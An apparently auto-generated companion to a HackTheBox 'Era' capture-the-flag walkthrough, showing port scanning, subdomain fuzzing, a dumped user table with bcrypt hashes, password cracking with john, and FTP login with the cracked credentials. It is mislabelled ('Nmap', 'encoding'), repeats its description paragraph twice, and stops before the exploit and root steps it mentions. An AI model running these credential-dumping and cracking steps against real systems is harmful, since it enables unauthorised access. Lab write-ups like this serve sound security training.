# Nmap

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9B848B8A186D0E1`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Medium/Era/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Era/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

For the footpath part, I think it is interesting that the ssh2exec exploit was hard to think of at first, but after code review, I could see this weakness. For the root part, the only coincidence is that we need to authenticate the binary with a certificate to ensure that the program can run correctly.

## Concept

For the footpath part, I think it is interesting that the ssh2exec exploit was hard to think of at first, but after code review, I could see this weakness. For the root part, the only coincidence is that we need to authenticate the binary with a certificate to ensure that the program can run correctly.

## Objective

Reproduce the documented solution for Nmap and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, ffuf, burpsuite, wget, netcat, python, file, john, openssl, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-27 13:14 UTC
Nmap scan report for {target_ip}
Host is up (0.45s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://era.htb/
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 175.38 seconds

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ ffuf -u http://era.htb -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host:FUZZ.era.htb" -fc 302

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://era.htb
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.era.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 302
________________________________________________

file                    [Status: 200, Size: 6765, Words: 2608, Lines: 234, Duration: 391ms]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ sqlite3 filedb.sqlite         
SQLite version 3.46.1 2024-08-13 09:16:08
Enter ".help" for usage hints.
sqlite> .tables
files  users
sqlite> select * from users;
1|admin_ef01cab31aa|$2y$10$wDbohsUaezf74d3sMNRPi.o93wDxJqphM2m0VVUp41If6WrYr.QPC|600|Maria|Oliver|Ottawa
2|eric|$2y$10$S9EOSDqF1RzNUvyVj7OtJ.mskgP1spN3g2dneU.D.ABQLhSV2Qvxm|-1|||
3|veronica|$2y$10$xQmS7JL8UT4B3jAYK7jsNeZ4I.YqaFFnZNA/2GCxLveQ805kuQGOK|-1|||
4|yuri|$2b$12$HkRKUdjjOdf2WuTXovkHIOXwVDfSrgCqqHPpE37uWejRqUWqwEL2.|-1|||
5|john|$2a$10$iccCEz6.5.W2p7CSBOr3ReaOqyNmINMH1LaqeQaL22a1T1V/IddE6|-1|||
6|ethan|$2a$10$PkV/LAd07ftxVzBHhrpgcOwD3G1omX4Dk2Y56Tv9DpuUV/dh/a1wC|-1|||
sqlite> select * from files;
54|files/site-backup-30-08-24.zip|1|1725044282
sqlite>

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ john yuri.hash --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X2])
Cost 1 (iteration count) is 4096 for all loaded hashes
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
mustang          (?)     
1g 0:00:00:15 DONE (2025-07-27 14:10) 0.06265g/s 18.79p/s 18.79c/s 18.79C/s adidas..bowwow
Use the "--show" option to display all of the cracked passwords reliably

┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ john eric.hash --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X2])
Cost 1 (iteration count) is 1024 for all loaded hashes
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
america          (?)     
1g 0:00:00:01 DONE (2025-07-27 14:47) 0.5747g/s 75.86p/s 75.86c/s 75.86C/s america..louise
Use the "--show" option to display all of the cracked passwords reliably
Session completed.

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ ftp {target_ip} 21  
Connected to {target_ip}.
220 (vsFTPd 3.0.5)
Name ({target_ip}:wither): yuri
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||31631|)
150 Here comes the directory listing.
drwxr-xr-x    2 0        0            4096 Jul 22 08:42 apache2_conf
drwxr-xr-x    3 0        0            4096 Jul 22 08:42 php8.1_conf

ftp> cd apache2_conf
250 Directory successfully changed.
ftp> ls
229 Entering Extended Passive Mode (|||55041|)
150 Here comes the directory listing.
-rw-r--r--    1 0        0            1332 Dec 08  2024 000-default.conf
-rw-r--r--    1 0        0            7224 Dec 08  2024 apache2.conf
-rw-r--r--    1 0        0             222 Dec 13  2024 file.conf
-rw-r--r--    1 0        0             320 Dec 08  2024 ports.conf

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ cat file.conf 

    ServerAdmin webmaster@localhost
    DocumentRoot /var/www/file
    ServerName file.era.htb
    ErrorLog ${APACHE_LOG_DIR}/error.log
    CustomLog ${APACHE_LOG_DIR}/access.log combined

┌──(wither㉿localhost)-[~/Templates/htb-labs/Era]
└─$ cat ports.conf  
# If you just change the port or add more ports here, you will likely also
# have to change the VirtualHost statement in
# /etc/apache2/sites-enabled/000-default.conf

Listen 80

        Listen 443

        Listen 443

# vim: syntax=apache ts=4 sw=4 sts=4 sr noet

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Medium/Era/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Medium/Era/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
